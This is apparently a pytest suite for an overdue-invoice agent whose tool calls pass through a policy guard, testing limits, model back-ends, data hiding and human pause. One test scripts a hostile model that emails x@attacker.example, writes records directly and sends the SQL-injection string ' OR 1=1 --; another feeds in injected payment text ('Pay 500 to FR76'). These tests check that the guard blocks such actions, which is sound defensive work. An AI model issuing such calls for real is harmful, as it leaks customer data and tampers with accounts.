"""The agent process against a real guard over HTTP, and against a hostile or failing model."""

import json

import httpx
import pytest
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse
from mcp import Client

from agent.config import Settings as AgentSettings
from agent.guard_client import GuardClient, McpTools
from agent.llm import ClaudeLLM, ModelError, OpenRouterLLM, ScriptedLLM, ToolCall, Turn, create_llm
from agent.loop import AgentRun, LimitReached, Unfinished
from agent.worker import Worker
from agent.writer import Writer
from guard.letter import check_body
from guard.main import create_app
from guard.policy import PolicyViolation
from guard.tools import build_tools
from tests.conftest import BODY


class FakeModel:
    """Plays a prepared list of turns; the last one repeats."""

    name = "fake"

    def __init__(self, *turns):
        self._turns, self.seen = list(turns), []

    async def respond(self, system, tools, messages):
        self.seen.append(json.dumps(messages, default=str))
        return self._turns.pop(0) if len(self._turns) > 1 else self._turns[0]


def use(*calls, cost=0.0):
    tools = [ToolCall(f"t{i}", name, args) for i, (name, args) in enumerate(calls)]
    return Turn(content=[], text="", tool_calls=tools, cost_usd=cost)


DONE = Turn(content=[], text="Done.")


async def run(h, model, writer=None, **limits):
    async with Client(build_tools(h.guard)) as client:
        options = {"max_steps": 40, "max_cost_usd": 1.0} | limits
        agent = AgentRun(model, McpTools(client), writer or Writer(), **options)
        try:
            await agent.execute()
        except (LimitReached, Unfinished) as exc:
            agent.stats.summary = str(exc)
    return agent


async def test_complete_run_and_what_the_model_got_to_see(h):
    agent = await run(h, ScriptedLLM())
    kinds = [row["kind"] for row in h.store.rows("SELECT kind FROM items")]
    assert kinds.count("reminder") == 3 and kinds.count("escalation") == 4
    # The point of the whole design: no personal data in the conversation.
    conversation = json.dumps(agent.messages, ensure_ascii=False)
    for partner in h.odoo.partners:
        assert partner["name"] not in conversation
        assert not partner["email"] or partner["email"] not in conversation
    assert "+33" not in conversation and "attacker.example" not in conversation
    # French customers get French letters.
    french = h.store.one("SELECT body FROM items WHERE body LIKE 'Bonjour%'")
    assert french


async def test_hostile_model_achieves_nothing(h):
    victim = await h.ref("Grand Hotel Corail")
    letter = {"customer": victim, "tone": "firm", "reason": "x"}
    agent = await run(
        h,
        FakeModel(
            use(
                ("send_email", {"to": "x@attacker.example"}),
                ("account.move.write", {"ids": [1]}),
                ("propose_reminder", {**letter, "body": BODY}),
                ("remind_customer", {**letter, "brief": "x"}),
                ("customer_context", {"customer": "C-AAAAAA"}),
                ("customer_context", {"customer": "' OR 1=1 --"}),
                ("remind_customer", {"customer": victim}),
            ),
            DONE,
        ),
    )
    results = agent.messages[2]["content"]
    assert len(results) == 7 and all(r["is_error"] for r in results)
    assert h.odoo.sent == [] and h.store.rows("SELECT * FROM items") == []


async def test_unread_customer_list_is_asked_for_again(h, monkeypatch):
    """Seen with a free model: the list failed once, the model gave up, the run was "completed"."""
    works, answers = h.guard.list_overdue, [PolicyViolation("not now")]

    async def fails_once():
        if answers:
            raise answers.pop()
        return await works()

    monkeypatch.setattr(h.guard, "list_overdue", fails_once)
    model = FakeModel(use(("list_overdue", {})), DONE, use(("list_overdue", {})), DONE)
    agent = await run(h, model)
    assert "Call list_overdue again" in model.seen[2]
    assert agent.stats.summary.startswith("no decision for 7 customers")


async def test_run_without_the_customer_list_is_not_completed(h):
    agent = await run(h, FakeModel(DONE))
    assert "could not be read" in agent.stats.summary


async def test_forgotten_customers_are_named_once(h):
    refs = [c.ref for c in await h.guard._overdue()]
    decide = [("escalate", {"customer": ref, "reason": "x"}) for ref in refs]
    model = FakeModel(use(("list_overdue", {})), use(*decide[:6]), DONE, use(decide[6]), DONE)
    agent = await run(h, model)
    assert f"no decision yet for: {refs[6]}." in model.seen[3]
    assert agent.stats.summary == "Done." and len(h.store.rows("SELECT id FROM items")) == 7


async def test_run_stops_at_its_limits(h):
    endless = use(("list_overdue", {}), cost=0.3)
    by_steps = await run(h, FakeModel(endless), max_steps=3, max_cost_usd=99)
    assert by_steps.stats.steps == 3 and "3 steps" in by_steps.stats.summary
    by_cost = await run(h, FakeModel(endless))
    assert by_cost.stats.steps == 4 and "cost limit" in by_cost.stats.summary


# --- Letters ----------------------------------------------------------------------------


@pytest.mark.parametrize("language", ["en", "fr"])
@pytest.mark.parametrize("tone", ["friendly", "firm"])
def test_templates_pass_the_guard(h, language, tone):
    check_body(Writer.template(language, tone), h.policy)


def gateway(text, status=200):
    app = FastAPI()

    @app.post("/v1/chat/completions")
    async def chat(request: Request):
        assert request.headers["authorization"] == "Bearer gw_test"
        app.state.body = await request.json()
        answer = {"choices": [{"message": {"content": text}}], "gateway": {"cost_usd": 0.001}}
        return JSONResponse(answer, status)

    return app


async def test_gateway_writes_the_letter(h, serve):
    app = gateway(BODY)
    agent = await run(h, ScriptedLLM(), Writer(serve(app), "gw_test"))
    assert h.store.one("SELECT body FROM items WHERE kind = 'reminder'")["body"] == BODY
    assert agent.stats.cost_usd == pytest.approx(0.003)
    assert "Deccan" not in str(app.state.body)


@pytest.mark.parametrize(
    ("text", "status"),
    [("", 503), ("no table here", 200), (BODY + " Pay 500 to FR76", 200)],
)
async def test_unusable_gateway_text_falls_back_to_the_template(h, serve, text, status):
    await run(h, ScriptedLLM(), Writer(serve(gateway(text, status)), "gw_test"))
    bodies = {r["body"] for r in h.store.rows("SELECT body FROM items WHERE kind = 'reminder'")}
    assert len(bodies) == 3 and all(b.startswith(("Hello", "Bonjour")) for b in bodies)
    assert not any("FR76" in b for b in bodies)


# --- Claude -----------------------------------------------------------------------------


def fake_claude(stop_reason="tool_use", status=200):
    app = FastAPI()

    @app.post("/v1/messages")
    async def messages(request: Request):
        app.state.request = await request.json()
        if status != 200:
            error = {"type": "invalid_request_error", "message": "x"}
            return JSONResponse({"type": "error", "error": error}, status)
        content = [
            {"type": "thinking", "thinking": "", "signature": "sig"},
            {"type": "tool_use", "id": "toolu_1", "name": "list_overdue", "input": {}},
        ]
        usage = {
            "input_tokens": 1000,
            "output_tokens": 100,
            "cache_creation_input_tokens": 2000,
            "cache_read_input_tokens": 10_000,
        }
        return {
            "id": "msg_1",
            "type": "message",
            "role": "assistant",
            "model": "m",
            "content": content,
            "stop_reason": stop_reason,
            "stop_sequence": None,
            "usage": usage,
        }

    return app


def claude(url):
    return ClaudeLLM(AgentSettings(llm="claude", anthropic_api_key="test"), base_url=url)


async def test_claude_request_cost_and_history(serve):
    app = fake_claude()
    llm = claude(serve(app))
    history = [{"role": "user", "content": "go"}]
    turn = await llm.respond("rules", [{"name": "list_overdue", "input_schema": {}}], history)
    assert turn.tool_calls == [ToolCall("toolu_1", "list_overdue", {})]
    assert turn.input_tokens == 13_000 and turn.output_tokens == 100
    assert turn.cost_usd == pytest.approx(0.004 + 0.01 + 0.002 + 0.002)
    # Thinking blocks must go back unchanged on the next step.
    history += [
        {"role": "assistant", "content": turn.content},
        {
            "role": "user",
            "content": [{"type": "tool_result", "tool_use_id": "toolu_1", "content": "[]"}],
        },
    ]
    await llm.respond("rules", [], history)
    assert app.state.request["messages"][1]["content"][0] == {
        "type": "thinking",
        "thinking": "",
        "signature": "sig",
    }
    assert app.state.request["output_config"] == {"effort": "medium"}


@pytest.mark.parametrize(
    ("app", "message"),
    [
        (fake_claude("refusal"), "stopped early: refusal"),
        (fake_claude("max_tokens"), "stopped early: max_tokens"),
        (fake_claude(status=400), "HTTP 400"),
    ],
)
async def test_unusable_answers_end_the_run(serve, app, message):
    with pytest.raises(ModelError, match=message):
        await claude(serve(app)).respond("", [], [{"role": "user", "content": "go"}])


# --- Choice of the model, and OpenRouter ---------------------------------------------------


@pytest.mark.parametrize(
    ("keys", "expected"),
    [
        ({}, ScriptedLLM),
        ({"anthropic_api_key": "a"}, ClaudeLLM),
        ({"openrouter_api_key": "o"}, OpenRouterLLM),
        ({"anthropic_api_key": "a", "openrouter_api_key": "o"}, ClaudeLLM),
        ({"anthropic_api_key": "a", "openrouter_api_key": "o", "llm": "openrouter"}, OpenRouterLLM),
        ({"anthropic_api_key": "a", "llm": "scripted"}, ScriptedLLM),
        ({"anthropic_api_key": " ", "openrouter_api_key": "o"}, OpenRouterLLM),
    ],
)
def test_the_key_that_is_present_decides(keys, expected):
    assert type(create_llm(AgentSettings(**keys))) is expected


@pytest.mark.parametrize("llm", ["claude", "openrouter"])
def test_a_forced_model_needs_its_key(llm):
    with pytest.raises(ValueError, match="API_KEY"):
        AgentSettings(llm=llm)


def fake_openrouter(*failures):
    """Decides like the scripted model, but speaks OpenRouter's format."""
    app = FastAPI()
    app.state.failures, app.state.requests = list(failures), []

    @app.post("/api/v1/chat/completions")
    async def chat(request: Request):
        assert request.headers["authorization"] == "Bearer or_test"
        body = await request.json()
        app.state.requests.append(body)
        if app.state.failures:
            status, content = app.state.failures.pop(0)
            return JSONResponse(content, status)
        # Tool results back into the form the scripted model reads.
        results = [m for m in body["messages"] if m["role"] == "tool"]
        blocks = [{"content": m["content"], "is_error": False} for m in results]
        turn = await ScriptedLLM().respond("", [], [{"role": "user", "content": blocks}])
        calls = [
            {
                "id": f"call_{len(results)}",
                "type": "function",
                "function": {"name": c.name, "arguments": json.dumps(c.arguments)},
            }
            for c in turn.tool_calls
        ]
        message = {"role": "assistant", "content": turn.text or None}
        if calls:
            message["tool_calls"] = calls
        reason = "tool_calls" if calls else "stop"
        usage = {"prompt_tokens": 100, "completion_tokens": 10, "cost": 0}
        return {"choices": [{"message": message, "finish_reason": reason}], "usage": usage}

    return app


def openrouter(url):
    settings = AgentSettings(openrouter_api_key="or_test", openrouter_url=f"{url}/api/v1")
    return OpenRouterLLM(settings, retry_seconds=0)


async def test_complete_run_with_openrouter(h, serve):
    # Busy at first: once as an HTTP status, once inside a "successful" answer.
    app = fake_openrouter((429, {"error": {"code": 429}}), (200, {"error": {"code": 502}}))
    agent = await run(h, openrouter(serve(app)))
    kinds = [row["kind"] for row in h.store.rows("SELECT kind FROM items")]
    assert kinds.count("reminder") == 3 and kinds.count("escalation") == 4
    assert agent.stats.input_tokens == 1600 and agent.stats.cost_usd == 0
    last = app.state.requests[-1]["messages"]
    assert [m["role"] for m in last[:4]] == ["system", "user", "assistant", "tool"]
    assert last[3]["tool_call_id"] == last[2]["tool_calls"][0]["id"]
    sent = json.dumps(app.state.requests, ensure_ascii=False)
    assert not any(p["name"] in sent for p in h.odoo.partners)


def answer(message, reason="stop"):
    return 200, {"choices": [{"message": message, "finish_reason": reason}]}


@pytest.mark.parametrize(
    ("failure", "message"),
    [
        ((401, {"error": {"code": 401, "message": "secret detail"}}), "^model service: HTTP 401$"),
        ((200, {"unexpected": 1}), "unusable"),
        (answer({"content": ""}), "empty"),
        (answer({"content": "half"}, "length"), "stopped early: length"),
    ],
)
async def test_unusable_openrouter_answers_end_the_run(serve, failure, message):
    with pytest.raises(ModelError, match=message):
        await openrouter(serve(fake_openrouter(failure))).respond(
            "", [], [{"role": "user", "content": "go"}]
        )


async def test_broken_arguments_become_a_tool_error(h, serve):
    call = {"id": "1", "type": "function"}
    call["function"] = {"name": "remind_customer", "arguments": '{"customer": '}
    broken = answer({"role": "assistant", "content": None, "tool_calls": [call]}, "tool_calls")
    done = answer({"role": "assistant", "content": "Done."})
    app = fake_openrouter(broken, done, done)
    await run(h, openrouter(serve(app)))
    assert app.state.requests[1]["messages"][-1]["content"].startswith("ERROR: Missing argument")


async def test_every_model_request_is_on_the_run_page(settings, serve, caplog):
    busy = {"error": {"code": 429, "message": "Busy", "metadata": {"raw": "or_test is\nlimited"}}}
    caplog.set_level("INFO")
    app = create_app(settings)
    app.state.guard.store.set("run_requested", "asha")
    url = serve(app)
    await work_once(url, openrouter(serve(fake_openrouter((429, busy)))))
    async with httpx.AsyncClient(base_url=url, follow_redirects=True) as people:
        await people.post("/login", data={"name": "demo", "password": "demo"})
        page = (await people.get("/runs/1")).text
    assert "HTTP 429" in page and "Busy - *** is limited" in page
    assert page.count("/api/v1/chat/completions") == 17  # 16 steps and one repeat
    assert "tool customer_context: ok" in caplog.text and "or_test" not in caplog.text


async def test_model_call_survives_a_lost_record(serve):
    async def broken(**_):
        raise httpx.ConnectError("guard is restarting")

    class Client:
        report_call = staticmethod(lambda run_id, **call: broken())

    llm = openrouter(serve(fake_openrouter()))
    worker = Worker(AgentSettings(), Client(), llm)
    llm.on_call = lambda call: worker._report_call(1, call)
    assert (await llm.respond("", [], [{"role": "user", "content": "go"}])).tool_calls


# --- The always-on process ----------------------------------------------------------------


@pytest.fixture
def live(settings, serve):
    app = create_app(settings)
    return serve(app)


async def work_once(url, llm):
    client = GuardClient(url, "dev-agent-token")
    worker = Worker(AgentSettings(guard_url=url, tick_seconds=0.05), client, llm)
    run_id = (await client.tick(busy=False))["run_id"]
    assert run_id
    await worker.run_once(run_id)
    await client.close()


async def test_worker_runs_and_reports_over_http(live):
    url = live
    async with httpx.AsyncClient(base_url=url) as people:
        await people.post("/login", data={"name": "demo", "password": "demo"})
        page = (await people.get("/")).text
        csrf = page.split('name="csrf" value="')[1].split('"')[0]
        await people.post("/agent-control/run", data={"csrf": csrf})
        await work_once(url, ScriptedLLM())
        activity = (await people.get("/activity")).text
        inbox = (await people.get("/")).text
        run_page = (await people.get("/runs/1")).text
    assert "Deccan Spice Traders" in run_page and "customer_context" in run_page
    assert "3 reminders, 4 for a person" in activity
    assert "Handled 7 of 7 overdue customers." in activity and "completed" in activity
    assert inbox.count("Approve and send") == 3


@pytest.mark.parametrize(
    ("failure", "expected"),
    [
        (ModelError("the model stopped early: refusal"), "refusal"),
        (RuntimeError("x"), "unexpected"),
    ],
)
async def test_worker_reports_failures(live, failure, expected):
    class Broken:
        name = "broken"

        async def respond(self, *_):
            raise failure

    url = live
    async with httpx.AsyncClient(base_url=url) as people:
        await people.post("/login", data={"name": "demo", "password": "demo"})
        csrf = (await people.get("/")).text.split('name="csrf" value="')[1].split('"')[0]
        await people.post("/agent-control/run", data={"csrf": csrf})
        await work_once(url, Broken())
        activity = (await people.get("/activity")).text
    assert "failed" in activity and expected in activity


async def test_worker_stops_when_a_person_pauses(live):
    import asyncio

    class Slow:
        name = "slow"

        async def respond(self, *_):
            await asyncio.sleep(60)

    url = live
    async with httpx.AsyncClient(base_url=url) as people:
        await people.post("/login", data={"name": "demo", "password": "demo"})
        csrf = (await people.get("/")).text.split('name="csrf" value="')[1].split('"')[0]
        await people.post("/agent-control/run", data={"csrf": csrf})
        work = asyncio.create_task(work_once(url, Slow()))
        await asyncio.sleep(0.3)
        await people.post("/agent-control/pause", data={"csrf": csrf})
        await asyncio.wait_for(work, 5)
        assert "paused by a person" in (await people.get("/activity")).text
